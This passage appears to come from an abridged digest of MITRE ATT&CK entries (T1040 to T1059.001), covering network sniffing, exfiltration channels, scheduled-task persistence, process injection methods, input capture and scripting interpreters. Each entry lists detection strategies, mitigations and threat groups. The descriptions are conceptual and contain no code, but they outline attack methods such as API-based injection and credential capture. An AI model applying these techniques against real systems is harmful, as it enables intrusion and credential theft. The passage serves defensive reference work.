Tactics: credential-access, discovery. Platforms: IaaS, Linux, macOS, Network Devices, Windows.
Adversaries may passively sniff network traffic to capture information about an environment, including authentication material passed over the network. Network sniffing refers to using the network interface on a system to monitor or capture information sent over a wired or wireless connection. An adversary may place a network interface into promiscuous mode to passively access data in transit over the network, or use span ports to capture a larger amount of data. Data captured via this technique may include user credentials, especially those sent over an insecure, unencrypted protocol. Techniques for name service resolution poisoning, such as Name Resolution Poisoning and SMB Relay, can also
Detection: Detection Strategy for Network Sniffing Across Platforms - Detects suspicious execution of network monitoring tools (e.g., Wireshark, tshark, Microsoft Message Analyzer), driver loading indicative of promiscuous mode, or non-admin user privilege escalation to access NICs for capture.
Mitigations: User Account Management; Multi-factor Authentication; Encrypt Sensitive Information; Network Segmentation
Used by: APT28, APT33, DarkVishnya, Kimsuky, Salt Typhoon, Sandworm Team

### T1041 Exfiltration Over C2 Channel
Tactics: exfiltration. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may steal data by exfiltrating it over an existing command and control channel. Stolen data is encoded into the normal communications channel using the same protocol as command and control communications.
Detection: Detection Strategy for Exfiltration Over C2 Channel - Identifies suspicious outbound traffic volume mismatches from processes that typically do not generate network activity, particularly over C2 protocols like HTTPS, DNS, or custom TCP/UDP ports, following file or data access.
Mitigations: Network Intrusion Prevention; Data Loss Prevention
Used by: APT3, APT32, APT38, APT39, Agrius, BlackByte

### T1046 Network Service Discovery
Tactics: discovery. Platforms: Containers, IaaS, Linux, macOS, Network Devices, Windows.
Adversaries may attempt to get a listing of services running on remote hosts and local network infrastructure devices, including those that may be vulnerable to remote software exploitation. Common methods to acquire this information include port, vulnerability, and/or wordlist scans using tools that are brought onto a system. Within cloud environments, adversaries may attempt to discover services running on other cloud hosts. Additionally, if the cloud environment is connected to an on-premises environment, adversaries may be able to identify services running on non-cloud systems as well. Within macOS environments, adversaries may use the native Bonjour application to discover services runn
Detection: Behavioral Detection Strategy for Network Service Discovery Across Platforms - Detects processes performing network enumeration (e.g., port scans, service probing) by correlating process creation, socket connections, and sequential destination IP probing within a time window.
Mitigations: Disable or Remove Feature or Program; Network Intrusion Prevention; Network Segmentation
Used by: APT32, APT39, APT41, Agrius, BackdoorDiplomacy, BlackByte

### T1047 Windows Management Instrumentation
Tactics: execution. Platforms: Windows.
Adversaries may abuse Windows Management Instrumentation (WMI) to execute malicious commands and payloads. WMI is designed for programmers and is the infrastructure for management data and operations on Windows systems. WMI is an administration feature that provides a uniform environment to access Windows system components. The WMI service enables both local and remote access, though the latter is facilitated by Remote Services such as Distributed Component Object Model and Windows Remote Management. Remote WMI over DCOM operates using port 135, whereas WMI over WinRM operates over port 5985 when using HTTP and 5986 for HTTPS. An adversary can use WMI to interact with local and remote system
Detection: Behavioral Detection Strategy for WMI Execution Abuse on Windows - Detects adversarial abuse of WMI to execute local or remote commands via WMIC, PowerShell, or COM API through a multi-event chain: process creation, command execution, and corresponding network connection if remote.
Mitigations: Privileged Account Management; Behavior Prevention on Endpoint; User Account Management; Execution Prevention
Used by: APT-C-36, APT29, APT32, APT41, APT42, Aquatic Panda

### T1048 Exfiltration Over Alternative Protocol
Tactics: exfiltration. Platforms: ESXi, IaaS, Linux, macOS, Network Devices, Office Suite, SaaS, Windows.
Adversaries may steal data by exfiltrating it over a different protocol than that of the existing command and control channel. The data may also be sent to an alternate network location from the main command and control server. Alternate protocols include FTP, SMTP, HTTP/S, DNS, SMB, or any other network protocol not being used as the main command and control channel. Adversaries may also opt to encrypt and/or obfuscate these alternate channels. Exfiltration Over Alternative Protocol can be done using various common operating system utilities such as Net/SMB or FTP. On macOS and Linux `curl` may be used to invoke protocols such as HTTP/S or FTP/S to exfiltrate data from a system. Many IaaS a
Detection: Behavioral Detection Strategy for Exfiltration Over Alternative Protocol - Detects unusual outbound file transfer behavior using protocols like FTP, SMB, SMTP, or DNS, involving non-standard processes, off-hour activity, or uncommonly high volume.
Mitigations: Network Segmentation; Data Loss Prevention; Filter Network Traffic; Network Intrusion Prevention; Restrict File and Directory Permissions
Used by: Play, TeamTNT

### T1048.001 Exfiltration Over Symmetric Encrypted Non-C2 Protocol
Tactics: exfiltration. Platforms: Linux, macOS, Windows, ESXi.
Adversaries may steal data by exfiltrating it over a symmetrically encrypted network protocol other than that of the existing command and control channel. The data may also be sent to an alternate network location from the main command and control server. Symmetric encryption algorithms are those that use shared or the same keys/secrets on each end of the channel. This requires an exchange or pre-arranged agreement/possession of the value used to encrypt and decrypt data. Network protocols that use asymmetric encryption often utilize symmetric encryption once keys are exchanged, but adversaries may opt to manually share keys and implement symmetric cryptographic algorithms (ex: RC4, AES) vic
Detection: Behavioral Detection Strategy for Exfiltration Over Symmetric Encrypted Non-C2 Protocol - Detects the execution of non-browser processes establishing outbound encrypted network connections using uncommon symmetric encryption protocols (e.g., AES via PowerShell or custom scripts) to alternate external destinations.
Mitigations: Filter Network Traffic; Network Intrusion Prevention; Network Segmentation

### T1048.002 Exfiltration Over Asymmetric Encrypted Non-C2 Protocol
Tactics: exfiltration. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may steal data by exfiltrating it over an asymmetrically encrypted network protocol other than that of the existing command and control channel. The data may also be sent to an alternate network location from the main command and control server. Asymmetric encryption algorithms are those that use different keys on each end of the channel. Also known as public-key cryptography, this requires pairs of cryptographic keys that can encrypt/decrypt data from the corresponding key. Each end of the communication channels requires a private key (only in the procession of that entity) and the public key of the other entity. The public keys of each entity are exchanged before encrypted comm
Detection: Detection of Exfiltration Over Asymmetric Encrypted Non-C2 Protocol - Detects non-browser processes that establish encrypted outbound connections (e.g., TLS/SSL) to unfamiliar or atypical destinations for the host/user, following a data staging or compression event.
Mitigations: Network Intrusion Prevention; Network Segmentation; Filter Network Traffic; Data Loss Prevention
Used by: APT28, APT38, CURIUM, MirrorFace, Storm-1811

### T1048.003 Exfiltration Over Unencrypted Non-C2 Protocol
Tactics: exfiltration. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may steal data by exfiltrating it over an un-encrypted network protocol other than that of the existing command and control channel. The data may also be sent to an alternate network location from the main command and control server. Adversaries may opt to obfuscate this data, without the use of encryption, within network protocols that are natively unencrypted (such as HTTP, FTP, or DNS). This may include custom or publicly available encoding/compression algorithms (such as base64) as well as embedding data within protocol headers and fields.
Detection: Detection of Exfiltration Over Unencrypted Non-C2 Protocol - Detects data access or staging events followed by outbound data flows using unencrypted protocols (e.g., FTP, HTTP) initiated by unexpected processes or to rare destinations.
Mitigations: Network Intrusion Prevention; Data Loss Prevention; Filter Network Traffic; Network Segmentation
Used by: APT32, APT33, Contagious Interview, FIN6, FIN8, Lazarus Group

### T1049 System Network Connections Discovery
Tactics: discovery. Platforms: ESXi, IaaS, Linux, macOS, Network Devices, Windows.
Adversaries may attempt to get a listing of network connections to or from the compromised system they are currently accessing or from remote systems by querying for information over the network. An adversary who gains access to a system that is part of a cloud-based environment may map out Virtual Private Clouds or Virtual Networks in order to determine what systems and services are connected. The actions performed are likely the same types of discovery techniques depending on the operating system, but the resulting information may include details about the networked cloud environment relevant to the adversary's goals. Cloud providers may have different ways in which their virtual networks 
Detection: Detection of System Network Connections Discovery Across Platforms - Detects usage of commands or binaries (e.g., netstat, PowerShell Get-NetTCPConnection) and WMI or API calls to enumerate local or remote network connections.
Used by: APT1, APT3, APT32, APT38, APT41, APT5

### T1052 Exfiltration Over Physical Medium
Tactics: exfiltration. Platforms: Linux, macOS, Windows.
Adversaries may attempt to exfiltrate data via a physical medium, such as a removable drive. In certain circumstances, such as an air-gapped network compromise, exfiltration could occur via a physical medium or device introduced by a user. Such media could be an external hard drive, USB drive, cellular phone, MP3 player, or other removable storage and processing device. The physical medium or device could be used as the final exfiltration point or to hop between otherwise disconnected systems.
Detection: Detection of Data Exfiltration via Removable Media - Detects removable drive insertion followed by unusual file access, compression, or staging activity by unauthorized users or unexpected processes.
Mitigations: Data Loss Prevention; Limit Hardware Installation; Disable or Remove Feature or Program

### T1052.001 Exfiltration over USB
Tactics: exfiltration. Platforms: Linux, Windows, macOS.
Adversaries may attempt to exfiltrate data over a USB connected physical device. In certain circumstances, such as an air-gapped network compromise, exfiltration could occur via a USB device introduced by a user. The USB device could be used as the final exfiltration point or to hop between otherwise disconnected systems.
Detection: Detection of USB-Based Data Exfiltration - Detects USB device insertion followed by high-volume or sensitive file access and staging activity by suspicious processes or accounts.
Mitigations: Disable or Remove Feature or Program; Limit Hardware Installation; Data Loss Prevention
Used by: Mustang Panda, Tropic Trooper

### T1053 Scheduled Task/Job
Tactics: execution, persistence, privilege-escalation. Platforms: Containers, ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may abuse task scheduling functionality to facilitate initial or recurring execution of malicious code. Utilities exist within all major operating systems to schedule programs or scripts to be executed at a specified date and time. A task can also be scheduled on a remote system, provided the proper authentication is met (ex: RPC and file and printer sharing in Windows environments). Scheduling a task on a remote system typically may require being a member of an admin or otherwise privileged group on the remote system. Adversaries may use task scheduling to execute programs at system startup or on a scheduled basis for persistence. These mechanisms can also be abused to run a pro
Detection: Cross-Platform Behavioral Detection of Scheduled Task/Job Abuse - Detects creation or modification of scheduled tasks using schtasks.exe, at.exe, or COM objects followed by execution of outlier processes tied to the scheduled job.
Mitigations: User Account Management; Operating System Configuration; Restrict File and Directory Permissions; Privileged Account Management; Audit

### T1053.002 At
Tactics: execution, persistence, privilege-escalation. Platforms: Windows, Linux, macOS.
Adversaries may abuse the at utility to perform task scheduling for initial or recurring execution of malicious code. The at utility exists as an executable within Windows, Linux, and macOS for scheduling tasks at a specified time and date. Although deprecated in favor of Scheduled Task's schtasks in Windows environments, using at requires that the Task Scheduler service be running, and the user to be logged on as a member of the local Administrators group. In addition to explicitly running the `at` command, adversaries may also schedule a task with at by directly leveraging the Windows Management Instrumentation `Win32_ScheduledJob` WMI class. On Linux and macOS, at may be invoked by the su
Detection: Cross-Platform Detection of Scheduled Task/Job Abuse via `at` Utility - Detects creation of scheduled tasks via `at.exe` or WMI `Win32_ScheduledJob` class, followed by execution of anomalous processes by svchost.exe or taskeng.exe.
Mitigations: Operating System Configuration; Audit; User Account Management; Privileged Account Management
Used by: APT18, BRONZE BUTLER, Threat Group-3390

### T1053.003 Cron
Tactics: execution, persistence, privilege-escalation. Platforms: Linux, macOS, ESXi.
Adversaries may abuse the `cron` utility to perform task scheduling for initial or recurring execution of malicious code. The `cron` utility is a time-based job scheduler for Unix-like operating systems. The ` crontab` file contains the schedule of cron entries to be run and the specified times for execution. Any `crontab` files are stored in operating system-specific file paths. An adversary may use `cron` in Linux or Unix environments to execute programs at system startup or on a scheduled basis for Persistence. In ESXi environments, cron jobs must be created directly via the crontab file (e.g., `/var/spool/cron/crontabs/root`).
Detection: Cross-Platform Detection of Cron Job Abuse for Persistence and Execution - Detects creation or modification of crontab entries by non-root users or from abnormal parent processes, followed by the execution of uncommon binaries at scheduled intervals.
Mitigations: Audit; User Account Management
Used by: APT38, APT5, Rocke

### T1053.005 Scheduled Task
Tactics: execution, persistence, privilege-escalation. Platforms: Windows.
Adversaries may abuse the Windows Task Scheduler to perform task scheduling for initial or recurring execution of malicious code. There are multiple ways to access the Task Scheduler in Windows. The schtasks utility can be run directly on the command line, or the Task Scheduler can be opened through the GUI within the Administrator Tools section of the Control Panel. In some cases, adversaries have used a .NET wrapper for the Windows Task Scheduler, and alternatively, adversaries have used the Windows netapi32 library and Windows Management Instrumentation (WMI) to create a scheduled task. Adversaries may also utilize the Powershell Cmdlet `Invoke-CimMethod`, which leverages WMI class `PS_Sc
Detection: Detection of Suspicious Scheduled Task Creation and Execution on Windows - Detects the creation, modification, or deletion of scheduled tasks through Task Scheduler, WMI, PowerShell, or API-based methods followed by execution from svchost.exe or taskeng.exe. Includes detection of hidden or anomalous scheduled task
Mitigations: Privileged Account Management; User Account Management; Audit; Operating System Configuration
Used by: APT-C-36, APT29, APT3, APT32, APT33, APT37

### T1053.006 Systemd Timers
Tactics: execution, persistence, privilege-escalation. Platforms: Linux.
Adversaries may abuse systemd timers to perform task scheduling for initial or recurring execution of malicious code. Systemd timers are unit files with file extension `.timer` that control services. Timers can be set to run on a calendar event or after a time span relative to a starting point. They can be used as an alternative to Cron in Linux environments. Systemd timers may be activated remotely via the `systemctl` command line utility, which operates over SSH. Each `.timer` file must have a corresponding `.service` file with the same name, e.g., `example.timer` and `example.service`. `.service` files are Systemd Service unit files that are managed by the systemd system and service manag
Detection: Behavioral Detection of Systemd Timer Abuse for Scheduled Execution - Detects adversarial abuse of systemd timers by correlating file creation/modification of .timer and .service units in system directories with the execution of abnormal child processes launched by 'systemd' (PID 1), especially as root.
Mitigations: Restrict File and Directory Permissions; User Account Management; Privileged Account Management
Used by: APT38

### T1053.007 Container Orchestration Job
Tactics: execution, persistence, privilege-escalation. Platforms: Containers.
Adversaries may abuse task scheduling functionality provided by container orchestration tools such as Kubernetes to schedule deployment of containers configured to execute malicious code. Container orchestration jobs run these automated tasks at a specific date and time, similar to cron jobs on a Linux system. Deployments of this type can also be configured to maintain a quantity of containers over time, automating the process of maintaining persistence within a cluster. In Kubernetes, a CronJob may be used to schedule a Job that runs one or more containers to perform specific tasks. An adversary therefore may utilize a CronJob to schedule deployment of a Job that executes malicious code in 
Detection: Detection of Malicious Kubernetes CronJob Scheduling - Detects abuse of container orchestration platforms (e.g., Kubernetes) where adversaries create CronJobs to maintain persistence or execute malicious Jobs across the cluster.
Mitigations: User Account Management; Privileged Account Management

### T1055 Process Injection
Tactics: stealth, privilege-escalation. Platforms: Linux, macOS, Windows.
Adversaries may inject code into processes in order to evade process-based defenses as well as possibly elevate privileges. Process injection is a method of executing arbitrary code in the address space of a separate live process. Running code in the context of another process may allow access to the process's memory, system/network resources, and possibly elevated privileges. Execution via process injection may also evade detection from security products since the execution is masked under a legitimate process. There are many different ways to inject code into a process, many of which abuse legitimate functionalities. These implementations exist for every major OS but are typically platform
Detection: Behavioral Detection of Process Injection Across Platforms - Detects process injection by correlating memory manipulation API calls (e.g., VirtualAllocEx, WriteProcessMemory), suspicious thread creation (e.g., CreateRemoteThread), and unusual DLL loads within another process's context.
Mitigations: Privileged Account Management; Behavior Prevention on Endpoint
Used by: APT32, APT37, APT38, APT41, APT5, BlackByte

### T1055.001 Dynamic-link Library Injection
Tactics: stealth, privilege-escalation. Platforms: Windows.
Adversaries may inject dynamic-link libraries (DLLs) into processes in order to evade process-based defenses as well as possibly elevate privileges. DLL injection is a method of executing arbitrary code in the address space of a separate live process. DLL injection is commonly performed by writing the path to a DLL in the virtual address space of the target process before loading the DLL by invoking a new thread. The write can be performed with native Windows API calls such as `VirtualAllocEx` and `WriteProcessMemory`, then invoked with `CreateRemoteThread` (which calls the `LoadLibrary` API responsible for loading the DLL). Variations of this method such as reflective DLL injection (writing
Detection: Behavioral Detection of DLL Injection via Windows API - Detects DLL injection through correlation of memory allocation and writing to remote process memory (e.g., VirtualAllocEx, WriteProcessMemory), followed by remote thread creation (e.g., CreateRemoteThread) that loads a suspicious or unsigne
Mitigations: Behavior Prevention on Endpoint
Used by: BackdoorDiplomacy, Kimsuky, Lazarus Group, Leviathan, Malteiro, Putter Panda

### T1055.002 Portable Executable Injection
Tactics: stealth, privilege-escalation. Platforms: Windows.
Adversaries may inject portable executables (PE) into processes in order to evade process-based defenses as well as possibly elevate privileges. PE injection is a method of executing arbitrary code in the address space of a separate live process. PE injection is commonly performed by copying code (perhaps without a file on disk) into the virtual address space of the target process before invoking it via a new thread. The write can be performed with native Windows API calls such as `VirtualAllocEx` and `WriteProcessMemory`, then invoked with `CreateRemoteThread` or additional code (ex: shellcode). The displacement of the injected code does introduce the additional requirement for functionalit
Detection: Behavioral Detection of PE Injection via Remote Memory Mapping - Detects PE injection through a behavioral sequence where one process opens (OpenProcess) a handle to another, allocates remote memory (VirtualAllocEx), writes a PE header (MZ) or shellcode (WriteProcessMemory), then initiates a new thread (
Mitigations: Behavior Prevention on Endpoint
Used by: Gorgon Group, Rocke

### T1055.003 Thread Execution Hijacking
Tactics: stealth, privilege-escalation. Platforms: Windows.
Adversaries may inject malicious code into hijacked processes in order to evade process-based defenses as well as possibly elevate privileges. Thread Execution Hijacking is a method of executing arbitrary code in the address space of a separate live process. Thread Execution Hijacking is commonly performed by suspending an existing process then unmapping/hollowing its memory, which can then be replaced with malicious code or the path to a DLL. A handle to an existing victim process is first created with native Windows API calls such as `OpenThread`. At this point the process can be suspended then written to, realigned to the injected code, and resumed via `SuspendThread `, `VirtualAllocEx`, 
Detection: Behavioral Detection of Thread Execution Hijacking via Thread Suspension and Context Switching - Detects hijacking of an existing thread (OpenThread) through a behavioral chain involving thread suspension (SuspendThread), memory modification (VirtualAllocEx + WriteProcessMemory), context manipulation (SetThreadContext), and thread resu
Mitigations: Behavior Prevention on Endpoint

### T1055.004 Asynchronous Procedure Call
Tactics: stealth, privilege-escalation. Platforms: Windows.
Adversaries may inject malicious code into processes via the asynchronous procedure call (APC) queue in order to evade process-based defenses as well as possibly elevate privileges. APC injection is a method of executing arbitrary code in the address space of a separate live process. APC injection is commonly performed by attaching malicious code to the APC Queue of a process's thread. Queued APC functions are executed when the thread enters an alterable state. A handle to an existing victim process is first created with native Windows API calls such as `OpenThread`. At this point `QueueUserAPC` can be used to invoke a function (such as `LoadLibrayA` pointing to a malicious DLL). A variation
Detection: Behavioral Detection of Asynchronous Procedure Call (APC) Injection via Remote Thread Queuing - Detects malicious injection behavior involving memory allocation, remote thread queuing via APC (e.g., QueueUserAPC), and altered thread context within another live process to execute unauthorized code under legitimate context.
Mitigations: Behavior Prevention on Endpoint
Used by: FIN8

### T1055.005 Thread Local Storage
Tactics: stealth, privilege-escalation. Platforms: Windows.
Adversaries may inject malicious code into processes via thread local storage (TLS) callbacks in order to evade process-based defenses as well as possibly elevate privileges. TLS callback injection is a method of executing arbitrary code in the address space of a separate live process. TLS callback injection involves manipulating pointers inside a portable executable (PE) to redirect a process to malicious code before reaching the code's legitimate entry point. TLS callbacks are normally used by the OS to set up and/or clean up data used by threads. Manipulating TLS callbacks may be performed by allocating and writing to specific offsets within a process’ memory space using other Process Inj
Detection: Detection Strategy for TLS Callback Injection via PE Memory Modification and Hollowing - Detects thread local storage (TLS) callback injection by monitoring memory modifications to PE headers and TLS directory structures during or after process hollowing events, followed by anomalous thread behavior prior to main entry point ex
Mitigations: Behavior Prevention on Endpoint

### T1055.008 Ptrace System Calls
Tactics: stealth, privilege-escalation. Platforms: Linux.
Adversaries may inject malicious code into processes via ptrace (process trace) system calls in order to evade process-based defenses as well as possibly elevate privileges. Ptrace system call injection is a method of executing arbitrary code in the address space of a separate live process. Ptrace system call injection involves attaching to and modifying a running process. The ptrace system call enables a debugging process to observe and control another process (and each individual thread), including changing memory and register values. Ptrace system call injection is commonly performed by writing arbitrary code into a running process (ex: `malloc`) then invoking that memory with `PTRACE_SET
Detection: Detection Strategy for Ptrace-Based Process Injection on Linux - Detects ptrace-based process injection by correlating audit logs of ptrace syscalls, memory modifications (e.g., poketext, pokedata), and suspicious register manipulation on a target process not normally debugged by the originator. Alerts o
Mitigations: Behavior Prevention on Endpoint; Privileged Account Management

### T1055.009 Proc Memory
Tactics: stealth, privilege-escalation. Platforms: Linux.
Adversaries may inject malicious code into processes via the /proc filesystem in order to evade process-based defenses as well as possibly elevate privileges. Proc memory injection is a method of executing arbitrary code in the address space of a separate live process. Proc memory injection involves enumerating the memory of a process via the /proc filesystem (`/proc/[pid]`) then crafting a return-oriented programming (ROP) payload with available gadgets/instructions. Each running process has its own directory, which includes memory mappings. Proc memory injection is commonly performed by overwriting the target processes’ stack using memory mappings provided by the /proc filesystem. This inf
Detection: Detection Strategy for /proc Memory Injection on Linux - Detects adversary behavior where a process enumerates and modifies another process's memory using /proc/[pid]/maps and /proc/[pid]/mem files. This includes identifying gadgets via memory mappings and overwriting process memory via low-level
Mitigations: Behavior Prevention on Endpoint; Restrict File and Directory Permissions

### T1055.011 Extra Window Memory Injection
Tactics: stealth, privilege-escalation. Platforms: Windows.
Adversaries may inject malicious code into a process via Extra Window Memory (EWM) in order to evade process-based defenses as well as possibly elevate privileges. EWM injection is a method of executing arbitrary code in the address space of a separate live process. Before creating a window, graphical Windows-based processes must register a windows class, which stipulates appearance and behavior (via windows procedures, which are functions that handle input/output of data). Registration of new windows classes can include a request for up to 40 bytes of EWM to be appended to the allocated memory of each instance of that class. This EWM is intended to store data specific to that window and has
Detection: Detection Strategy for Extra Window Memory (EWM) Injection on Windows - Detects adversary manipulation of Extra Window Memory (EWM) in a GUI process, where the attacker uses SetWindowLong or SetClassLong to redirect function pointers to injected shellcode stored in shared memory, then triggers execution via a w
Mitigations: Behavior Prevention on Endpoint

### T1055.012 Process Hollowing
Tactics: stealth, privilege-escalation. Platforms: Windows.
Adversaries may inject malicious code into suspended and hollowed processes in order to evade process-based defenses. Process hollowing is a method of executing arbitrary code in the address space of a separate live process. Process hollowing is commonly performed by creating a process in a suspended state then unmapping/hollowing its memory, which can then be replaced with malicious code. A victim process can be created with native Windows API calls such as `CreateProcess`, which includes a flag to suspend the processes primary thread. At this point the process can be unmapped using APIs calls such as `ZwUnmapViewOfSection` or `NtUnmapViewOfSection` before being written to, realigned to the
Detection: Detection Strategy for Process Hollowing on Windows - Detects adversary use of suspended process creation, using the CREATE_SUSPENDED flag via CreateProcess, followed by unmapping the memory of the child process (NtUnmapViewOfSection) and replacing it with malicious code via VirtualAllocEx/Wri
Mitigations: Behavior Prevention on Endpoint
Used by: APT-C-36, BlackByte, Gorgon Group, Kimsuky, Patchwork, TA2541

### T1055.013 Process Doppelgänging
Tactics: stealth, privilege-escalation. Platforms: Windows.
Adversaries may inject malicious code into a process via process doppelgänging in order to evade process-based defenses as well as possibly elevate privileges. Process doppelgänging is a method of executing arbitrary code in the address space of a separate live process. Windows Transactional NTFS (TxF) was introduced in Vista as a method to perform safe file operations. To ensure data integrity, TxF enables only one transacted handle to write to a file at a given time. Until the write handle transaction is terminated, all other handles are isolated from the writer and may only read the committed version of the file that existed at the time the handle was opened. To avoid corruption, TxF perf
Detection: Detection Strategy for Process Doppelgänging on Windows - Detects adversary abuse of Transactional NTFS (TxF) and undocumented process loading mechanisms (e.g., NtCreateProcessEx) to create a hollowed process from an uncommitted, maliciously tainted file image in memory, later executed via NtCreat
Mitigations: Behavior Prevention on Endpoint
Used by: Leafminer

### T1055.014 VDSO Hijacking
Tactics: stealth, privilege-escalation. Platforms: Linux.
Adversaries may inject malicious code into processes via VDSO hijacking in order to evade process-based defenses as well as possibly elevate privileges. Virtual dynamic shared object (vdso) hijacking is a method of executing arbitrary code in the address space of a separate live process. VDSO hijacking involves redirecting calls to dynamically linked shared libraries. Memory protections may prevent writing executable code to a process via Ptrace System Calls. However, an adversary may hijack the syscall interface code stubs mapped into a process from the vdso shared object to execute syscalls to open and map a malicious shared object. This code can then be invoked by redirecting the executio
Detection: Detection Strategy for VDSO Hijacking on Linux - Detects the redirection of syscall execution flow via modification of VDSO code stubs or GOT entries to load and execute a malicious shared object through mmap and ptrace.
Mitigations: Behavior Prevention on Endpoint

### T1055.015 ListPlanting
Tactics: stealth, privilege-escalation. Platforms: Windows.
Adversaries may abuse list-view controls to inject malicious code into hijacked processes in order to evade process-based defenses as well as possibly elevate privileges. ListPlanting is a method of executing arbitrary code in the address space of a separate live process. Code executed via ListPlanting may also evade detection from security products since the execution is masked under a legitimate process. List-view controls are user interface windows used to display collections of items. Information about an application's list-view settings is stored within the process' memory in a `SysListView32` control. ListPlanting (a form of message-passing "shatter attack") may be performed by copying
Detection: Detection Strategy for ListPlanting Injection on Windows - Detects the use of message-based injection by monitoring for sequences involving FindWindow (EnumWindows or EnumChildWindows), VirtualAllocEx or related API calls, combined with suspicious PostMessage/SendMessage (e.g., LVM_SETITEMPOSITION)
Mitigations: Behavior Prevention on Endpoint

### T1056 Input Capture
Tactics: collection, credential-access. Platforms: Linux, macOS, Network Devices, Windows.
Adversaries may use methods of capturing user input to obtain credentials or collect information. During normal system usage, users often provide credentials to various different locations, such as login pages/portals or system dialog boxes. Input capture mechanisms may be transparent to the user (e.g. Credential API Hooking) or rely on deceiving the user into providing input into what they believe to be a genuine service (e.g. Web Portal Capture).
Detection: Behavioral Detection of Input Capture Across Platforms - Monitors for abnormal process behavior and API calls like SetWindowsHookEx, GetAsyncKeyState, or device input polling commonly used for keystroke logging.
Used by: APT39, APT42, Storm-1811

### T1056.001 Keylogging
Tactics: collection, credential-access. Platforms: Linux, macOS, Network Devices, Windows.
Adversaries may log user keystrokes to intercept credentials as the user types them. Keylogging is likely to be used to acquire credentials for new access opportunities when OS Credential Dumping efforts are not effective, and may require an adversary to intercept keystrokes on a system for a substantial period of time before credentials can be successfully captured. In order to increase the likelihood of capturing credentials quickly, an adversary may also perform actions such as clearing browser cookies to force users to reauthenticate to systems. Keylogging is the most prevalent type of input capture, with many different ways of intercepting keystrokes. Some methods include: * Hooking API
Detection: Behavioral Detection of Keylogging Activity Across Platforms - Monitors suspicious usage of Windows API calls like SetWindowsHookEx, GetKeyState, or polling functions within non-UI service processes, combined with Registry or driver modifications.
Used by: APT28, APT3, APT32, APT38, APT39, APT41

### T1056.002 GUI Input Capture
Tactics: collection, credential-access. Platforms: Linux, macOS, Windows.
Adversaries may mimic common operating system GUI components to prompt users for credentials with a seemingly legitimate prompt. When programs are executed that need additional privileges than are present in the current user context, it is common for the operating system to prompt the user for proper credentials to authorize the elevated privileges for the task (ex: Bypass User Account Control). Adversaries may mimic this functionality to prompt users for credentials with a seemingly legitimate prompt for a number of reasons that mimic normal usage, such as a fake installer requiring additional access or a fake malware removal suite. This type of prompt can be used to collect credentials via
Detection: Behavioral Detection of Spoofed GUI Credential Prompts - Detects suspicious use of PowerShell, .NET, or script interpreters to spawn processes that mimic UAC prompts, often with credential capture dialogue boxes invoked from non-standard parent processes.
Mitigations: User Training
Used by: APT38, FIN4, RedCurl

### T1056.003 Web Portal Capture
Tactics: collection, credential-access. Platforms: Linux, macOS, Windows.
Adversaries may install code on externally facing portals, such as a VPN login page, to capture and transmit credentials of users who attempt to log into the service. For example, a compromised login page may log provided user credentials before logging the user in to the service. This variation on input capture may be conducted post-compromise using legitimate administrative access as a backup measure to maintain network access through External Remote Services and Valid Accounts or as part of the initial compromise by exploitation of the externally facing web service.
Detection: Detection of Credential Harvesting via Web Portal Modification - Detects unauthorized modifications to login-facing web server files (e.g., index.php, login.js) typically tied to VPN, SSO, or intranet portals. Correlates suspicious file changes with remote access artifacts or web shell behavior.
Mitigations: Privileged Account Management
Used by: Kimsuky, Winter Vivern

### T1056.004 Credential API Hooking
Tactics: collection, credential-access. Platforms: Windows, Linux, macOS.
Adversaries may hook into Windows application programming interface (API) functions and Linux system functions to collect user credentials. Malicious hooking mechanisms may capture API or function calls that include parameters that reveal user authentication credentials. Unlike Keylogging, this technique focuses specifically on API functions that include parameters that reveal user credentials. In Windows, hooking involves redirecting calls to these functions and can be implemented via: * **Hooks procedures**, which intercept and execute designated code in response to events such as messages, keystrokes, and mouse inputs. * **Import address table (IAT) hooking**, which use modifications to a
Detection: Detection of Credential Harvesting via API Hooking - Detects credential harvesting via userland API hooking (e.g., SetWindowsHookEx, IAT, or inline patching) by correlating memory modifications with hook installation functions and suspicious module loads in credential-sensitive processes like
Used by: PLATINUM

### T1057 Process Discovery
Tactics: discovery. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may attempt to get information about running processes on a system. Information obtained could be used to gain an understanding of common software/applications running on systems within the network. Administrator or otherwise elevated access may provide better process details. Adversaries may use the information from Process Discovery during automated discovery to shape follow-on behaviors, including whether or not the adversary fully infects the target and/or attempts specific actions. In Windows environments, adversaries could obtain details on running processes using the Tasklist utility via cmd or `Get-Process` via PowerShell. Information about processes can also be extracted
Detection: Detection of Adversarial Process Discovery Behavior - Identifies adversary behavior that launches commands or invokes APIs to enumerate active processes (e.g., tasklist.exe, Get-Process, or CreateToolhelp32Snapshot). Detects execution combined with parent process lineage, network session conte
Used by: APT1, APT28, APT3, APT37, APT38, APT5

### T1059 Command and Scripting Interpreter
Tactics: execution. Platforms: Containers, ESXi, IaaS, Identity Provider, Linux, macOS, Network Devices, Office Suite, SaaS, Windows.
Adversaries may abuse command and script interpreters to execute commands, scripts, or binaries. These interfaces and languages provide ways of interacting with computer systems and are a common feature across many different platforms. Most systems come with some built-in command-line interface and scripting capabilities, for example, macOS and Linux distributions include some flavor of Unix Shell while Windows installations include the Windows Command Shell and PowerShell. There are also cross-platform interpreters such as Python, as well as those commonly associated with client applications such as JavaScript and Visual Basic. Adversaries may abuse these technologies in various ways as a m
Detection: Behavioral Detection of Command and Scripting Interpreter Abuse - Detects the execution of scripting or command interpreters (e.g., powershell.exe, cmd.exe, wscript.exe) outside expected administrative time windows or from abnormal user contexts, often followed by encoded/obfuscated arguments or secondary
Mitigations: Limit Software Installation; Code Signing; Disable or Remove Feature or Program; Execution Prevention; Antivirus/Antimalware
Used by: APT19, APT32, APT37, APT39, Dragonfly, FIN5

### T1059.001 PowerShell
Tactics: execution. Platforms: Windows, Linux, macOS.
Adversaries may abuse PowerShell commands and scripts for execution. PowerShell is a powerful interactive command-line interface and scripting environment included in the Windows operating system. PowerShell can also be installed on Linux and macOS. Adversaries can use PowerShell to perform a number of actions, including discovery of information and execution of code. Examples include the `Start-Process` cmdlet which can be used to run an executable and the `Invoke-Command` cmdlet which runs a command locally or on a remote computer (though administrator permissions are required to use PowerShell to connect to remote systems). PowerShell may also be used to download and run executables from 
Detection: Abuse of PowerShell for Arbitrary Execution - Detects behavioral chains where PowerShell is launched with encoded commands, unusual parent processes, or suspicious modules loaded, potentially followed by network connections or child process spawning. Supports detection of both direct (
